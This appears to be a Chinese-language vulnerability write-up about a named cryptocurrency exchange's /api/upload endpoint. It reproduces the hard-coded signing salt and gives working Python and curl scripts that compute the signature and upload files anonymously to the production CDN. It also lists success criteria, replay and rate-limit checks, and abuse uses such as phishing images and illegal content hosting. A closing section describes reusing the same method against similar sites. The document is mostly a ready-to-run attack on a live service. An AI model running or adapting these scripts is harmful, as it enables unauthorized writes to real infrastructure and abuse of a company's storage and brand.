# BTCC www.btcc.com /api/upload 零鉴权匿名图片上传 → 写入生产图片 CDN

> 目标：https://www.btcc.com（Next.js 前端）
> 类别：unauthorized / low
> 签名：sign = MD5("BCAPI20220816" + unix_ts_seconds)
> 落地：https://img2.btuserlog.com/btcc/mis/<yyyymmdd>/<uuid>.png（ACAO:*，公网匿名可读）

## 一、前置条件

1. 能访问 `https://www.btcc.com`（HTTPS/443）。
2. **不需要**账号、Cookie、Authorization/token、设备指纹。
3. 本机 `python3` + `requests`（装不了就按文末 curl 版发）。
4. 执行机若挂了系统代理，`requests` 必须 `trust_env=False`，`curl` 必须 `--noproxy '*'`，
   否则可能拿到代理页/改写后的 multipart，形成假成功或假失败。
5. 盐值来源（两条互相印证的渠道）：
   - Web：`GET https://www.btcc.com/_next/static/chunks/pages/_app-*.js`
     里面可见 `e=Date.parse(new Date())/1e3+''`、`u=md5('BCAPI20220816'+e)`、
     `(c=new FormData).append('file',r,r.name),c.append('ts',a),c.append('sign',u)`、`url:'/api/upload'`。
   - App：解包官方 APK（见知识库条目 `btcc-android-apk-hardcoded-trulioo-kyc-and-sign-key`），
     `Lgw/com/android/http/request/ApiServiceUpload;.uploadPicture` 参数表同样含
     `ts`/`serverName`/`BCAPI20220816`/`sign`。

## 二、可复现脚本（Python）

```python
#!/usr/bin/env python3
# btcc_upload_anon.py
# 用途：验证 www.btcc.com /api/upload 的硬编码签名盐导致零鉴权匿名上传。
# 只传无害 1x1 PNG；验证完请自行删除对象。
import base64, hashlib, time, sys
import requests

TARGET = sys.argv[1] if len(sys.argv) > 1 else "https://www.btcc.com"
SALT   = "BCAPI20220816"          # 硬编码在前端 _app-*.js 与 Android dex 中
PNG1x1 = base64.b64decode(
    "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg=="
)

def md5_sign(ts: str) -> str:
    return hashlib.md5((SALT + ts).encode()).hexdigest()

def main():
    s = requests.Session()
    s.trust_env = False           # 关键：绕过系统代理对 multipart 的改写
    ts = str(int(time.time()))    # 必须是「秒」，不是毫秒
    sign = md5_sign(ts)
    files = {"file": ("a.png", PNG1x1, "image/png")}
    data  = {"ts": ts, "sign": sign}
    r = s.post(TARGET.rstrip("/") + "/api/upload",
               files=files, data=data,
               headers={"lang": "en-US"},
               timeout=20, verify=True)
    print("POST", r.status_code, r.text[:500])
    try:
        url = r.json()["data"][0]["result"]
    except Exception:
        print("[!] 未拿到 result，先看上面的回显")
        return
    back = s.get(url, timeout=20, verify=True)
    print("GET ", back.status_code, back.headers.get("content-type"),
          back.headers.get("access-control-allow-origin"),
          "len=", len(back.content))
    print("OK" if back.status_code == 200 and back.content == PNG1x1 else "回读不一致")

if __name__ == "__main__":
    main()
```

## 三、curl 版（对照验证）

```bash
TS=$(date +%s)
SIGN=$(printf '%s' "BCAPI20220816${TS}" | md5sum | cut -d' ' -f1)
# 造 1x1 PNG
base64 -d > /tmp/a.png <<'B64'
iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==
B64

curl -sS --noproxy '*' 'https://www.btcc.com/api/upload' \
  -H 'lang: en-US' \
  -F 'file=@/tmp/a.png;filename=a.png;type=image/png' \
  -F "ts=${TS}" -F "sign=${SIGN}"
```

## 四、判据（全中才算成立）

1. 上传响应 `HTTP 200` 且 body 形如：

```json
{"code":200,"message":"操作成功",
 "data":[{"result":"https://img2.btuserlog.com/btcc/mis/20261117/ffdf9e66-9b28-4468-b6a0-c184865bd8c9.png",
          "success":true}]}
```

2. **零凭据**（无 Cookie / 无 Authorization）GET 该 `result` URL：

```
HTTP/2 200
content-type: image/png
access-control-allow-origin: *
content-length: 71
```

3. 回读字节与上传件一致（说明不是转存到别处/占位图）。
4. （佐证，可选）签名无时间窗：用 1 小时前的 `ts` 及其 `sign` 重放仍返回 `success:true`；
   连续 20+ 次上传未触发限流。

## 五、影响与边界

- **成立的部分**：匿名写入生产 CDN + 对象公网可读 + `ACAO:*` → 可被任何站点跨域引用，
  等于免费图床；URL 落在 `img2.btuserlog.com` 且路径带 `btcc/`，具品牌背书，
  可被用于钓鱼图片、违法内容托管，并消耗对方存储/带宽（低危但真实）。
- **不成立的部分**：服务端对上传内容做可识别栅格图片校验，
  HTML / SVG / JS / 双扩展名等无法落地，**不能**升级为存储型 XSS、webshell 或木马宿主；
  回吐 Content-Type 由服务端决定，不要臆测可控。
- 因此定级 low，按「对象存储/CDN 匿名写入 + 品牌背书」交付，不要写成 getshell。

## 六、失败时的常见原因

| 现象 | 原因 |
|---|---|
| `ts` 用毫秒 | 服务端按秒比对，签名永远错 → 400/签名错误 |
| 签名大小写不符 | `md5()` 结果用 32 位小写 hex，别大写 |
| 传 HTML/SVG/纯文本 | 预期被拒：只接受可识别栅格图片（PNG/JPEG 等） |
| 返回代理页 / 502 / 空 body | 走了系统代理，改 `trust_env=False` / `--noproxy '*'` |
| 字段名写成 `image`/`upload` | 字段必须叫 `file`，且 filename 带图片后缀、`type` 为 `image/*` |
| 上传成功但读 404 | CDN 有短延迟，稍后重试；或换了域名入口导致对象落在别的前缀 |

## 七、复用建议

- 同族交易所/金融站：优先在 `/_next/static/chunks/**/_app-*.js`、`app.*.js` 里搜
  `md5(`、`sign`、`ts`、`FormData`、`/api/upload`、`BCAPI` 之类常量，
  凡是「固定盐 + 时间戳」的签名都按本配方复算一次。
- 定位到签名后，判定顺序固定为：①匿名上传 → ②零凭据回读 → ③内容类型边界（能否夹带 HTML/SVG）
  → ④重放/限流。③ 全负时按 low 收口，不要继续找 XSS。